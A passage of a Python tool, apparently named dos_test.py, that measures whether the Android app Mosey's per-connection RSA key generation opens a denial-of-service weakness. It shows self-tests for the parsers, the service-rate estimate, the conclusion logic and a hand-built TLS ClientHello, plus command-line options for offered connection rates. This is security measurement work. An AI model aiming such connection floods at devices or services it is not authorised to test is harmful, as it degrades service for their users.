    def check(name, cond, detail=""):
        """Record one check, printing PASS or FAIL.

        Args:
            name: the sentence describing what was checked.
            cond: the result. Truthy passes.
            detail: optional text shown on failure.
        """
        if cond:
            print("  PASS  %s" % name)
        else:
            print("  FAIL  %s   %s" % (name, detail))
            failures.append(name)

    # --- 1. /proc stat parsing -------------------------------------------
    print("1. /proc/<pid>/task/<tid>/stat parsing, fields 14 and 15")
    line = _synth_stat(9147, "mosey.nio", 1234, 567, processor=5, nthreads=91)
    r = parse_proc_stat_line(line)
    check("bare stat line: tid", r and r["tid"] == 9147, repr(r))
    check("bare stat line: comm", r and r["comm"] == "mosey.nio", repr(r))
    check("field 14 utime", r and r["utime"] == 1234, repr(r))
    check("field 15 stime", r and r["stime"] == 567, repr(r))
    check("ticks is utime+stime", r and r["ticks"] == 1801, repr(r))
    check("field 20 num_threads", r and r["num_threads"] == 91, repr(r))
    check("field 39 processor", r and r["processor"] == 5, repr(r))

    pfx = _synth_stat(9147, "mosey.nio", 10, 20,
                      prefix="/proc/9130/task/9147/stat")
    r2 = parse_proc_stat_line(pfx)
    check("grep -H prefixed line: tid from path", r2 and r2["tid"] == 9147, repr(r2))
    check("grep -H prefixed line: path kept",
          r2 and r2["path"] == "/proc/9130/task/9147/stat", repr(r2))

    # comm may contain spaces and parentheses. This is the classic /proc trap:
    # splitting on whitespace or on the first ')' both give wrong answers.
    nasty = _synth_stat(555, "we (are) evil x", 7, 3)
    r3 = parse_proc_stat_line(nasty)
    check("comm containing spaces and parentheses",
          r3 and r3["comm"] == "we (are) evil x" and r3["utime"] == 7 and r3["stime"] == 3,
          repr(r3))
    check("rubbish input returns None", parse_proc_stat_line("not a stat line") is None)
    check("empty input returns None", parse_proc_stat_line("") is None)
    check("truncated line returns None", parse_proc_stat_line("1 (x) S 1 2 3") is None)

    block = "\n".join([
        _synth_stat(100, "mosey", 500, 100, prefix="/proc/100/task/100/stat"),
        _synth_stat(101, "Binder:100_2", 5, 1, prefix="/proc/100/task/101/stat"),
        "grep: /proc/100/task/102/stat: No such file or directory",
        _synth_stat(103, "pool-1-thread-1", 0, 0, prefix="/proc/100/task/103/stat"),
    ])
    tasks = parse_task_block(block)
    check("block parse skips grep errors and keeps 3 tasks", len(tasks) == 3, sorted(tasks))

    # --- 2. tick to per cent ----------------------------------------------
    print("")
    print("2. tick deltas to per cent of one core (CLK_TCK=100)")
    check("100 ticks in 1.0s = 100 per cent",
          abs(cpu_percent(0, 100, 1.0, 100) - 100.0) < 1e-9)
    check("21 ticks in 1.0s = 21 per cent",
          abs(cpu_percent(1000, 1021, 1.0, 100) - 21.0) < 1e-9)
    check("100 ticks over 2.0s = 50 per cent",
          abs(cpu_percent(0, 100, 2.0, 100) - 50.0) < 1e-9)
    check("counter going backwards clamps to 0", cpu_percent(100, 50, 1.0, 100) == 0.0)
    check("zero elapsed does not divide by zero", cpu_percent(0, 100, 0.0, 100) == 0.0)

    # --- 3. ss parsing -----------------------------------------------------
    print("")
    print("3. ss -ltnp parsing, wildcard detection and accept queue")
    ss_text = (
        "State  Recv-Q Send-Q  Local Address:Port  Peer Address:Port Process\n"
        "LISTEN 0      50            0.0.0.0:34339        0.0.0.0:*    "
        'users:(("d.android.mosey",pid=9130,fd=79))\n'
        "LISTEN 41     50               [::]:34339           [::]:*    "
        'users:(("d.android.mosey",pid=9130,fd=80))\n'
        "LISTEN 0      4        127.0.0.1:5037         0.0.0.0:*\n"
        "LISTEN 0      10     192.168.1.44:8080         0.0.0.0:*\n"
    )
    socks = parse_ss_listening(ss_text)
    check("four listening sockets parsed", len(socks) == 4, len(socks))
    check("port extracted from IPv4 row", socks[0]["port"] == 34339, socks[0])
    check("0.0.0.0 recognised as wildcard", socks[0]["wildcard"] is True, socks[0])
    check("[::] recognised as wildcard", socks[1]["wildcard"] is True, socks[1])
    check("127.0.0.1 is NOT wildcard", socks[2]["wildcard"] is False, socks[2])
    check("192.168.1.44 is NOT wildcard", socks[3]["wildcard"] is False, socks[3])
    check("accept queue depth read from Recv-Q", socks[1]["recvq"] == 41, socks[1])
    check("backlog limit read from Send-Q", socks[1]["sendq"] == 50, socks[1])
    check("owning pid extracted", socks[0]["pids"] == [9130], socks[0])
    filtered = parse_ss_listening(ss_text, want_pids=[9130])
    check("pid filter keeps only Mosey's sockets", len(filtered) == 4, len(filtered))
    filtered2 = parse_ss_listening(ss_text, want_pids=[1])
    check("pid filter drops sockets with a different pid",
          all(s["pids"] == [] for s in filtered2), filtered2)

    # Attribution must be strict. Reporting the wrong socket would send an hour
    # of load at, say, the adb daemon and produce a confident wrong answer.
    attributed = attribute_sockets(socks, [9130], MOSEY_PACKAGE)
    check("attribution by pid selects exactly Mosey's two sockets",
          len(attributed) == 2 and all(s["port"] == 34339 for s in attributed),
          attributed)
    check("attribution by pid excludes adb's own port 5037",
          all(s["port"] != 5037 for s in attributed), attributed)
    by_name = attribute_sockets(socks, [], MOSEY_PACKAGE)
    check("with no pid known, the truncated comm still attributes it",
          len(by_name) == 2 and all(s["port"] == 34339 for s in by_name), by_name)
    unowned = parse_ss_listening(
        "LISTEN 0 4 127.0.0.1:5037 0.0.0.0:*\n"
        "LISTEN 0 50 0.0.0.0:8080 0.0.0.0:*\n")
    check("an unattributable listener is never claimed as Mosey's",
          attribute_sockets(unowned, [], MOSEY_PACKAGE) == [],
          attribute_sockets(unowned, [], MOSEY_PACKAGE))
    check("nor when a pid is known but matches nothing",
          attribute_sockets(unowned, [9130], MOSEY_PACKAGE) == [])

    # --- 4. /proc/net/tcp fallback ----------------------------------------
    print("")
    print("4. /proc/net/tcp[6] fallback parsing, attribution by uid")
    net_tcp = (
        "  sl  local_address rem_address   st tx_queue:rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
        "   0: 00000000:8623 00000000:0000 0A 00000032:00000029 00:00000000 00000000 10238    0 5512345 1\n"
        "   1: 0100007F:13AD 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0    0 5500001 1\n"
        "   2: 00000000:0016 00000000:0000 01 00000000:00000000 00:00000000 00000000     0    0 5500002 1\n"
    )
    rows = parse_proc_net_tcp(net_tcp)
    check("only LISTEN (0A) rows kept", len(rows) == 2, rows)
    check("hex port 8623 decodes to 34339", rows[0]["port"] == 34339, rows[0])
    check("all-zero address is wildcard", rows[0]["wildcard"] is True, rows[0])
    check("loopback address is not wildcard", rows[1]["wildcard"] is False, rows[1])
    check("accept queue from rx_queue", rows[0]["recvq"] == 0x29, rows[0])
    check("backlog from tx_queue", rows[0]["sendq"] == 0x32, rows[0])
    byuid = parse_proc_net_tcp(net_tcp, uid_filter=10238)
    check("uid filter selects the app's socket",
          len(byuid) == 1 and byuid[0]["port"] == 34339, byuid)

    # --- 5. sysfs and thermal ---------------------------------------------
    print("")
    print("5. sysfs value parsing, battery and thermal zones")
    kv = parse_kv_files(
        "/sys/class/thermal/thermal_zone0/temp:34000\n"
        "/sys/class/thermal/thermal_zone1/temp:41200\n"
        "grep: /sys/class/thermal/thermal_zone9/temp: Permission denied\n")
    check("two readable zones, error line ignored", len(kv) == 2, kv)
    tmax, zone = thermal_max_c(kv)
    check("millidegrees converted, max picked",
          abs(tmax - 41.2) < 1e-6 and zone.endswith("zone1/temp"), (tmax, zone))
    tmax2, _ = thermal_max_c({"/z/temp": "412"})
    check("decidegrees handled", abs(tmax2 - 41.2) < 1e-6, tmax2)
    tmax3, _ = thermal_max_c({"/z/temp": "41"})
    check("plain degrees handled", abs(tmax3 - 41.0) < 1e-6, tmax3)
    tmax4, _ = thermal_max_c({"/z/temp": "rubbish"})
    check("unparseable zone ignored", tmax4 is None, tmax4)
    batt = parse_kv_files("/sys/class/power_supply/battery/current_now:-1250000\n")
    check("negative battery current parsed",
          float(list(batt.values())[0]) == -1250000.0, batt)

    # --- 6. summary table formatting --------------------------------------
    print("")
    print("6. summary table formatting")
    synth_rows = [
        {"offered_rate": 0, "achieved_rate": 0.0, "busiest_comm": "mosey.nio",
         "busiest_cpu_pct": 0.4, "proc_cpu_pct": 1.2, "threads_over_50": 0.0,
         "accept_queue_max": 0, "battery_mean": -180000.0, "temp_mean_c": 31.5},
        {"offered_rate": 4, "achieved_rate": 3.95, "busiest_comm": "mosey.nio",
         "busiest_cpu_pct": 92.1, "proc_cpu_pct": 104.0, "threads_over_50": 1.0,
         "accept_queue_max": 3, "battery_mean": -820000.0, "temp_mean_c": 36.2},
        {"offered_rate": 64, "achieved_rate": 4.6, "busiest_comm": "mosey.nio",
         "busiest_cpu_pct": 99.2, "proc_cpu_pct": 118.0, "threads_over_50": 1.0,
         "accept_queue_max": 50, "battery_mean": -1450000.0, "temp_mean_c": 43.8},
        # A row where the phone fell off the bus: everything missing.
        {"offered_rate": 128},
    ]
    table = format_summary_table(synth_rows)
    tlines = table.splitlines()
    expected_width = sum(w for (_a, _b, w, _k, _f) in TABLE_COLUMNS)
    check("header is two lines plus a rule", len(tlines) == 3 + len(synth_rows), len(tlines))
    check("every line is exactly the declared width",
          all(len(l) == expected_width for l in tlines),
          [len(l) for l in tlines])
    check("headers name the required columns",
          all(h in tlines[0] for h in ("offered", "achieved", "busiest", "process")),
          tlines[0])
    check("achieved rate rendered to 2dp", "4.60" in tlines[5], tlines[5])
    check("busiest thread name appears", "mosey.nio" in tlines[4], tlines[4])
    check("large negative battery value not mangled", "-1450000" in tlines[5], tlines[5])
    check("missing values render as a dash, not a crash",
          tlines[6].count("-") >= 8 and "128" in tlines[6], tlines[6])
    long_name_row = [{"offered_rate": 1, "achieved_rate": 1.0,
                      "busiest_comm": "a" * 60, "busiest_cpu_pct": 1.0,
                      "proc_cpu_pct": 1.0, "threads_over_50": 0,
                      "accept_queue_max": 0, "battery_mean": 0, "temp_mean_c": 0}]
    t2 = format_summary_table(long_name_row).splitlines()
    check("over-long thread name is truncated, layout preserved",
          all(len(l) == expected_width for l in t2), [len(l) for l in t2])
    check("empty row list still renders a header",
          len(format_summary_table([]).splitlines()) == 3)

    probe_table = format_probe_table([
        {"offered_rate": 4, "probe_sent": 30, "probe_ok": 30, "probe_timeout": 0,
         "probe_p50_ms": 120.0, "probe_p95_ms": 300.0, "probe_max_ms": 410.0,
         "recovery_s": 0.2},
        {"offered_rate": 64, "probe_sent": 30, "probe_ok": 1, "probe_timeout": 29,
         "probe_p50_ms": 9100.0, "probe_p95_ms": 9100.0, "probe_max_ms": 9100.0,
         "recovery_s": None},
    ])
    plines = probe_table.splitlines()
    check("probe table renders two data rows", len(plines) == 5, len(plines))
    check("probe table pads a missing recovery time", plines[4].rstrip().endswith("-"),
          repr(plines[4]))

    # --- 7. percentiles ----------------------------------------------------
    print("")
    print("7. percentile helper")
    check("median of 1..9 is 5", percentile(list(range(1, 10)), 50) == 5)
    check("true median averages the middle two when the count is even",
          median([3.16, 4.75]) == 3.955, median([3.16, 4.75]))
    check("true median of an odd count is the middle value", median([1, 9, 5]) == 5)
    check("true median of nothing is None", median([]) is None)
    check("p95 of 1..100 is near 96", 94 <= percentile(list(range(1, 101)), 95) <= 96,
          percentile(list(range(1, 101)), 95))
    check("percentile of empty list is None", percentile([], 50) is None)
    check("percentile ignores None entries", percentile([None, 5, None], 50) == 5)

    # --- 7b. the drain-based service rate ---------------------------------
    print("")
    print("7b. service rate measured by timing the accept queue draining")
    load = [{"phase": "rate_8", "t_rel_s": 100.0, "accept_queue": 20},
            {"phase": "rate_8", "t_rel_s": 101.0, "accept_queue": 42}]
    recov = [{"phase": "recover_8", "t_rel_s": 102.0, "accept_queue": 37},
             {"phase": "recover_8", "t_rel_s": 106.0, "accept_queue": 18},
             {"phase": "recover_8", "t_rel_s": 110.0, "accept_queue": 0}]
    rate, q0, drain, done = estimate_service_rate(load, recov)
    check("42 queued cleared in 9 s reads as 4.67 conn/s",
          abs(rate - 42 / 9.0) < 1e-6 and q0 == 42 and abs(drain - 9.0) < 1e-6,
          (rate, q0, drain))
    check("a drain that reached zero is flagged complete", done is True, done)
    check("that lands on the RSA prediction of 4.76 conn/s", 4.0 < rate < 5.5, rate)
    r_none = estimate_service_rate(
        [{"phase": "r", "t_rel_s": 1.0, "accept_queue": 0}],
        [{"phase": "v", "t_rel_s": 2.0, "accept_queue": 0}])
    check("an empty queue yields no estimate rather than a wrong one",
          r_none[0] is None, r_none)
    r_shallow = estimate_service_rate(
        [{"phase": "r", "t_rel_s": 1.0, "accept_queue": 1}],
        [{"phase": "v", "t_rel_s": 2.0, "accept_queue": 0}])
    check("a one-deep queue is too shallow to time and is discarded",
          r_shallow[0] is None, r_shallow)
    r_stuck = estimate_service_rate(
        [{"phase": "r", "t_rel_s": 1.0, "accept_queue": 50}],
        [{"phase": "v", "t_rel_s": 2.0, "accept_queue": 50},
         {"phase": "v", "t_rel_s": 30.0, "accept_queue": 49}])
    check("a queue that barely moves yields no estimate", r_stuck[0] is None, r_stuck)
    check("no queue data at all is handled",
          estimate_service_rate([], []) == (None, None, None, False))
    # Partial drain: the window ended before the queue emptied, but it fell far
    # enough for the slope to be the service rate.
    r_part = estimate_service_rate(
        [{"phase": "r", "t_rel_s": 100.0, "accept_queue": 51}],
        [{"phase": "v", "t_rel_s": 101.0, "accept_queue": 50},
         {"phase": "v", "t_rel_s": 114.0, "accept_queue": 14}])
    check("a partial drain is measured from its slope",
          abs(r_part[0] - 37 / 14.0) < 1e-6 and r_part[1] == 51, r_part)
    check("a partial drain is flagged incomplete, so it can be deprioritised",
          r_part[3] is False, r_part)
    r_corr = estimate_service_rate(
        [{"phase": "r", "t_rel_s": 0.0, "accept_queue": 40}],
        [{"phase": "v", "t_rel_s": 10.0, "accept_queue": 0}],
        extra_arrival_rate=0.5)
    check("connections arriving during the drain are added back in",
          abs(r_corr[0] - 4.5) < 1e-6, r_corr)
    # The in-flight tail: the queue keeps rising for two seconds after the load
    # stops, because connections already on the wire are still landing. Timing
    # must start from the peak or the rate comes out far too low.
    r_tail = estimate_service_rate(
        [{"phase": "r", "t_rel_s": 200.0, "accept_queue": 44}],
        [{"phase": "v", "t_rel_s": 201.0, "accept_queue": 48},
         {"phase": "v", "t_rel_s": 202.0, "accept_queue": 50},
         {"phase": "v", "t_rel_s": 212.0, "accept_queue": 0}])
    check("timing starts at the queue peak, not at the load stopping",
          abs(r_tail[0] - 5.0) < 1e-6 and r_tail[2] == 10.0, r_tail)

    # --- 7c. the new instruments -------------------------------------------
    print("")
    print("7c. whole-device CPU, process liveness and window coverage")
    cpus = parse_proc_stat_cpus(
        "cpu  100 0 100 800 0 0 0 0 0 0\n"
        "cpu0 50 0 50 300 0 0 0 0 0 0\n"
        "cpu1 10 0 10 380 0 0 0 0 0 0\n"
        "intr 1 2 3\n")
    check("three cpu lines parsed, intr ignored", len(cpus) == 3, sorted(cpus))
    check("aggregate busy is total minus idle",
          abs(100.0 * (cpus["cpu"]["total"] - cpus["cpu"]["idle"])
              / cpus["cpu"]["total"] - 20.0) < 1e-9)
    check("iowait counts as idle", cpus["cpu0"]["idle"] == 300, cpus["cpu0"])
    check("malformed input gives nothing, not an exception",
          parse_proc_stat_cpus("cpu x y z\nrubbish") == {})
    st = parse_proc_stat_line(
        "4805 (mosey) S 1 4805 0 0 -1 4194560 100 0 0 0 "
        "11 22 0 0 20 0 91 0 7788 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20")
    check("field 22 starttime read", st and st["starttime"] == 7788, st)

    # The bug that produced "achieved 1.28 conn/s" from a full 16 conn/s step:
    # five surviving samples divided by a sixty second nominal window.
    thin = [{"phase": "p", "t_rel_s": float(i), "offered_rate": 16,
             "d_accepted": 16, "accept_queue": 5} for i in range(5)]
    thin_row = summarise_window(thin, "p", 16, 60.0, [], [])
    check("rate uses the seconds actually watched, not the nominal window",
          thin_row["achieved_rate"] is not None and thin_row["achieved_rate"] > 10.0,
          thin_row["achieved_rate"])
    check("thin coverage is recorded",
          thin_row["coverage"] is not None and thin_row["coverage"] < 0.2,
          thin_row["coverage"])
    thin_notes = []
    summarise_window(thin, "p", 16, 60.0, [], thin_notes)
    check("thin coverage raises a note", any("per cent of the window" in n
                                             for n in thin_notes), thin_notes)

    full = [{"phase": "q", "t_rel_s": float(i), "offered_rate": 8,
             "d_accepted": 8, "accept_queue": 1} for i in range(60)]
    full_row = summarise_window(full, "q", 8, 60.0, [], [])
    check("a fully covered window is unaffected",
          abs(full_row["achieved_rate"] - 8.14) < 0.2, full_row["achieved_rate"])

    # --- 8. the conclusion logic ------------------------------------------
    print("")
    print("8. conclusion logic against synthetic sweeps")
    # Note the shape being asserted here: 'achieved_rate' keeps tracking the
    # offered rate up to 8 conn/s because the kernel is completing handshakes
    # into the backlog. The knee must still be found at 4, from the accept
    # queue and the measured service rate, not from the connect counter.
    hol_rows = [
        # The idle baseline. Its only job here is to show the probe works when
        # nothing is wrong. Without it, no claim about a legitimate client
        # being denied service is allowed, which is the lesson of 10 August.
        {"offered_rate": 0, "achieved_rate": 0.0, "busiest_cpu_pct": 2.0,
         "proc_cpu_pct": 3.0, "threads_over_50": 0.0, "busiest_comm": "mosey.nio",
         "probe_timeout": 0, "probe_ok": 14, "probe_responded": 14,
         "probe_p50_ms": 200.0, "probe_resp_p50_ms": 200.0, "probe_max_ms": 260.0,
         "accept_queue_med": 0, "accept_queue_max": 0, "served_rate": None},
        {"offered_rate": 1, "achieved_rate": 1.0, "busiest_cpu_pct": 22.0,
         "proc_cpu_pct": 26.0, "threads_over_50": 0.0, "busiest_comm": "mosey.nio",
         "probe_timeout": 0, "probe_max_ms": 250.0, "accept_queue_med": 0,
         "accept_queue_max": 0, "served_rate": None},
        {"offered_rate": 2, "achieved_rate": 2.0, "busiest_cpu_pct": 45.0,
         "proc_cpu_pct": 50.0, "threads_over_50": 0.0, "busiest_comm": "mosey.nio",
         "probe_timeout": 0, "probe_max_ms": 300.0, "accept_queue_med": 0,
         "accept_queue_max": 1, "served_rate": None},
        {"offered_rate": 4, "achieved_rate": 3.9, "busiest_cpu_pct": 88.0,
         "proc_cpu_pct": 96.0, "threads_over_50": 1.0, "busiest_comm": "mosey.nio",
         "probe_timeout": 0, "probe_max_ms": 900.0, "accept_queue_med": 0,
         "accept_queue_max": 2, "served_rate": None},
        {"offered_rate": 8, "achieved_rate": 7.8, "busiest_cpu_pct": 99.0,
         "proc_cpu_pct": 108.0, "threads_over_50": 1.0, "busiest_comm": "mosey.nio",
         "probe_timeout": 5, "probe_max_ms": 9000.0, "accept_queue_med": 22,
         "accept_queue_max": 42, "served_rate": 4.7, "drain_complete": True},
        {"offered_rate": 64, "achieved_rate": 4.6, "busiest_cpu_pct": 99.5,
         "proc_cpu_pct": 112.0, "threads_over_50": 1.0, "busiest_comm": "mosey.nio",
         "probe_timeout": 29, "probe_max_ms": 10000.0, "accept_queue_med": 50,
         "accept_queue_max": 50, "served_rate": 4.8, "drain_complete": True},
    ]
    v, knee, plateau, text = derive_conclusion(hol_rows, cores=8)
    check("textbook head-of-line sweep is CONFIRMED", v == "CONFIRMED", v)
    check("knee found at 4 conn/s despite connects succeeding at 8", knee == 4, knee)
    check("ceiling taken from the measured service rate, not the connect count",
          plateau is not None and 4.0 < plateau < 5.5, plateau)
    check("conclusion text mentions the knee and the prediction",
          "4.76" in text and "CONFIRMED" in text)
    # A shallow, noisy partial measurement must not outvote a clean one.
    mixed = [dict(r) for r in hol_rows]
    mixed[2]["served_rate"] = 1.51      # noise from a one-deep queue
    mixed[2]["drain_complete"] = False
    _v, _k, mixed_ceiling, _t = derive_conclusion(mixed, cores=8)
    check("a partial-drain outlier does not drag down a complete-drain median",
          abs(mixed_ceiling - 4.75) < 1e-6, mixed_ceiling)

    scaling_rows = [
        {"offered_rate": r, "achieved_rate": float(r), "busiest_cpu_pct": 30.0,
         "proc_cpu_pct": 200.0, "threads_over_50": 4.0, "busiest_comm": "pool-2-thread",
         "probe_timeout": 0, "probe_max_ms": 40.0, "accept_queue_med": 0,
         "accept_queue_max": 0, "served_rate": None}
        for r in (0, 1, 2, 4, 8, 16, 32, 64)
    ]
    for r in scaling_rows:
        r["probe_ok"] = 14
        r["probe_responded"] = 14
        r["probe_p50_ms"] = 40.0
        r["probe_resp_p50_ms"] = 40.0
    v2, knee2, plateau2, text2 = derive_conclusion(scaling_rows, cores=8)
    check("a healthy, scaling server is NOT OBSERVED", v2 == "NOT OBSERVED", v2)
    check("healthy server has its knee at the top rate tried", knee2 == 64, knee2)

    # The defect of 10 August, as a regression test. Every probe times out
    # under load, but not one was ever answered at idle either, so the probe
    # is not an instrument and no denial of service may be claimed.
    blind = [dict(r) for r in hol_rows]
    for r in blind:
        r["probe_ok"] = 0
        r["probe_responded"] = 0
        r["probe_p50_ms"] = None
        r["probe_resp_p50_ms"] = None
    vb, _kb, _pb, blind_text = derive_conclusion(blind, cores=8)
    check("a probe that never worked cannot confirm a denial of service",
          vb != "CONFIRMED" and "CANNOT BE JUDGED" in blind_text, vb)

    v3, knee3, plateau3, text3 = derive_conclusion([], cores=8)
    check("no data gives INSUFFICIENT DATA", v3 == "INSUFFICIENT DATA", v3)

    # A stall is a stall whether the client gave up or merely waited five
    # seconds. Judging on timeouts alone would pass a twentyfold blowout.
    slow_rows = [dict(r) for r in hol_rows]
    for r in slow_rows:
        r["probe_timeout"] = 0
        r["probe_ok"] = 14
        r["probe_responded"] = 14
    slow_rows[0]["probe_p50_ms"] = 210.0
    slow_rows[1]["probe_p50_ms"] = 210.0
    slow_rows[-1]["probe_p50_ms"] = 4990.0
    _v, _k, _p, slow_text = derive_conclusion(slow_rows, cores=8)
    check("latency inflation alone counts as a stall",
          "Prediction 3" in slow_text and "factor of 24" in slow_text,
          [l for l in slow_text.splitlines() if "factor" in l])
    fast_rows = [dict(r) for r in hol_rows]
    for r in fast_rows:
        r["probe_timeout"] = 0
        r["probe_ok"] = 14
        r["probe_responded"] = 14
        r["probe_p50_ms"] = 210.0
        r["probe_resp_p50_ms"] = 210.0
    _v, _k, _p, fast_text = derive_conclusion(fast_rows, cores=8)
    check("steady low latency is not called a stall",
          "NOT observed. Probe connections kept getting answers promptly" in fast_text)

    single_core = derive_conclusion(hol_rows, cores=1)[0]
    check("single-core device cannot claim the signature outright",
          single_core in ("PARTIAL", "NOT OBSERVED"), single_core)

    # --- 9. TLS ClientHello construction -----------------------------------
    print("")
    print("9. probe ClientHello construction")
    ch = build_client_hello("mosey.local")
    check("TLS record type is handshake (0x16)", ch[0] == 0x16, ch[:1])
    check("record length matches the body", struct.unpack("!H", ch[3:5])[0] == len(ch) - 5,
          (struct.unpack("!H", ch[3:5])[0], len(ch) - 5))
    check("handshake type is ClientHello (0x01)", ch[5] == 0x01, ch[5:6])
    hs_len = int.from_bytes(ch[6:9], "big")
    check("handshake length matches", hs_len == len(ch) - 9, (hs_len, len(ch) - 9))
    check("client version is TLS 1.2 (0x0303)", ch[9:11] == b"\x03\x03", ch[9:11])
    check("SNI is carried", b"mosey.local" in ch)
    check("two ClientHellos differ (random is random)",
          build_client_hello() != build_client_hello())

    # --- 10. target parsing -------------------------------------------------
    print("")
    print("10. --target parsing")
    check("host:port", parse_target("192.168.1.44:34339") == ("192.168.1.44", 34339))
    check("bracketed IPv6 with scope",
          parse_target("[fe80::5cc5:4dff:fe89:f211%awdl0]:34339")
          == ("fe80::5cc5:4dff:fe89:f211%awdl0", 34339))
    check("hostname:port", parse_target("pixel.local:8080") == ("pixel.local", 8080))

    # --- 11. section splitting of the sampler's device output ---------------
    print("")
    print("11. sampler output section splitting")
    device_out = (
        "__PROC__\n" + _synth_stat(9130, "id.android.mosey", 900, 100) + "\n"
        "__TASK__\n"
        + _synth_stat(9130, "id.android.mosey", 900, 100,
                      prefix="/proc/9130/task/9130/stat") + "\n"
        + _synth_stat(9147, "mosey.nio", 800, 50,
                      prefix="/proc/9130/task/9147/stat") + "\n"
        "__THERM__\n/sys/class/thermal/thermal_zone0/temp:38000\n"
        "__BATT__\n/sys/class/power_supply/battery/current_now:-900000\n"
        "__SS__\nLISTEN 12 50 [::]:34339 [::]:*\n"
        "__END__\n")
    sect = Sampler._split_sections(device_out)
    check("all five sections recovered",
          set(["PROC", "TASK", "THERM", "BATT", "SS"]).issubset(set(sect)), sorted(sect))
    check("task section yields two threads", len(parse_task_block(sect["TASK"])) == 2)
    check("ss section yields the listener with a 12-deep accept queue",
          parse_ss_listening(sect["SS"])[0]["recvq"] == 12, sect["SS"])

    # --- 12. the transcript tee -------------------------------------------
    print("")
    print("12. transcript capture, including stderr")

    class _Sink(object):
        """Minimal stand-in for a stream, so this test needs no temp file."""

        def __init__(self):
            """Start with nothing captured."""
            self.text = ""

        def write(self, s):
            """Capture one write.

            Args:
                s: the text written.

            Returns:
                The number of characters, as a real stream would.
            """
            self.text += s
            return len(s)

        def flush(self):
            """Accept a flush and do nothing. Nothing is buffered here."""
            pass

    console, transcript = _Sink(), _Sink()
    tee_lock = threading.Lock()
    out_tee = Tee(console, transcript, tee_lock, "out")
    err_tee = Tee(console, transcript, tee_lock, "err")
    out_tee.write("hello from stdout\n")
    err_tee.write("something went wrong\n")
    out_tee.write("split ")       # a write with no newline must not be lost
    out_tee.write("across calls\n")
    check("stdout reaches the console", "hello from stdout" in console.text)
    check("stdout reaches the transcript", "hello from stdout" in transcript.text)
    check("stderr reaches the transcript too",
          "something went wrong" in transcript.text, transcript.text)
    check("stderr is tagged so it can be told apart",
          "[stderr] something went wrong" in transcript.text, transcript.text)
    check("stdout is not tagged", "[stderr] hello" not in transcript.text)
    check("a line split across writes is joined, not doubled",
          transcript.text.count("split across calls") == 1, transcript.text)
    check("every transcript line carries a timestamp",
          all(re.match(r"^\d{2}:\d{2}:\d{2} ", l)
              for l in transcript.text.splitlines() if l.strip()),
          transcript.text.splitlines())
    partial = _Sink()
    t3 = Tee(_Sink(), partial, tee_lock, "out")
    t3.write("no newline at the end")
    t3.flush()
    check("a trailing line with no newline is still flushed out",
          "no newline at the end" in partial.text, partial.text)

    print("")
    hr("=")
    if failures:
        print("SELF TEST FAILED: %d of the checks above did not pass." % len(failures))
        for f in failures:
            print("   %s" % f)
        return 1
    print("SELF TEST PASSED: every check above is green.")
    print("Parsing, table formatting and conclusion logic behave correctly on")
    print("synthetic input. What this cannot test is the phone: adb, /proc access,")
    print("the real socket and the real timings still need a device.")
    return 0


# ---------------------------------------------------------------------------
# main
# ---------------------------------------------------------------------------


def build_parser():
    """Build the command-line parser.

    Returns:
        The configured ArgumentParser. Separated from ``main`` so that
        --self-test can exercise argument handling, including the --target
        parser, without running anything.
    """
    p = argparse.ArgumentParser(
        prog="dos_test.py",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description=(
            "Measure whether Mosey's per-connection RSA-2048 key generation makes the\n"
            "accept path a denial-of-service surface, and whether the failure is\n"
            "head-of-line blocking rather than CPU exhaustion.\n"
            "\n"
            "Just run it. The defaults are the experiment.\n"),
        epilog=(
            "EXAMPLES\n"
            "  python3 dos_test.py                     the whole experiment, about eight minutes\n"
            "  python3 dos_test.py --dry-run           preflight and falsifier only, no load\n"
            "  python3 dos_test.py --self-test         unit tests, no phone required\n"
            "  python3 dos_test.py --transport direct  force the Wi-Fi path, not USB\n"
            "\n"
            "Everything is written to a timestamped directory and then zipped. Keep the\n"
            "zip back. You do not need to read the terminal.\n"))
    p.add_argument("--rates", default=None,
                   help="comma separated offered connection rates, in "
                        "connections per second. Default: %s, which bisects "
                        "the interval the predicted knee falls in so that the "
                        "knee resolves to the nearest connection per second. "
                        "Widen it only if the handset serves the whole ladder; "
                        "rates above about 8 add nothing, because the accept "
                        "queue already shows the collapse at 8 and the "
                        "diagnostic channel drowns above 16."
                        % ",".join(str(r) for r in DEFAULT_RATES))
    p.add_argument("--duration", type=float, default=DEFAULT_DURATION_S,
                   help="seconds of load offered at each rate. Default: %.0f. "
                        "The whole sweep must stay inside the ten minutes "
                        "Android allows \"Receiving: Everyone\" to remain on, "
                        "so raising this means dropping rates."
                        % DEFAULT_DURATION_S)
    p.add_argument("--baseline", type=float, default=DEFAULT_BASELINE_S,
                   help="seconds of idle sampling before the sweep, which is "
                        "what every loaded reading is compared against. "
                        "Default: %.0f. Raise it on a handset with noisy "
                        "background activity; lowering it makes the idle "
                        "comparison weaker." % DEFAULT_BASELINE_S)
    p.add_argument("--recovery", type=float, default=DEFAULT_RECOVERY_S,
                   help="seconds of idle between rates, so the handset returns "
                        "to baseline before the next one. Default: %.0f. Raise "
                        "it if the queue has not drained by the time the next "
                        "rate starts, which the drain estimate will show."
                        % DEFAULT_RECOVERY_S)
    p.add_argument("--sample-hz", type=float, default=DEFAULT_SAMPLE_HZ,
                   help="how often per-thread CPU and queue depth are read "
                        "from the handset, in Hz. Default: %.0f. At 1 Hz a "
                        "queue drain was covered by six samples end to end, "
                        "carrying about 20 per cent quantisation error, which "
                        "is why the default is twice that. Raising it further "
                        "loads the same debug channel the sampler measures "
                        "over." % DEFAULT_SAMPLE_HZ)
    p.add_argument("--dry-run", action="store_true",
                   help="run the preflight and the falsifier and stop, "
                        "offering no load at all. Default: off. This is the "
                        "right first command against any handset: it proves "
                        "adb, root and the socket read work, and it degrades "
                        "nothing.")
    p.add_argument("--self-test", action="store_true",
                   help="run the built-in checks over the parsers, the "
                        "arithmetic and the conclusion logic, then exit. "
                        "Default: off. Needs no handset, no network and no "
                        "root, and finishes in seconds.")
    p.add_argument("--package", default=MOSEY_PACKAGE,
                   help="Android package under test. Default: %s. Change it "
                        "only to point the same instrument at a different "
                        "application; every reported result used the default."
                        % MOSEY_PACKAGE)
    p.add_argument("--serial", default=os.environ.get("ANDROID_SERIAL"),
                   help="adb serial of the handset to use. Default: the value "
                        "of ANDROID_SERIAL, or unset. Needed only when more "
                        "than one device is attached, in which case adb "
                        "refuses to guess.")
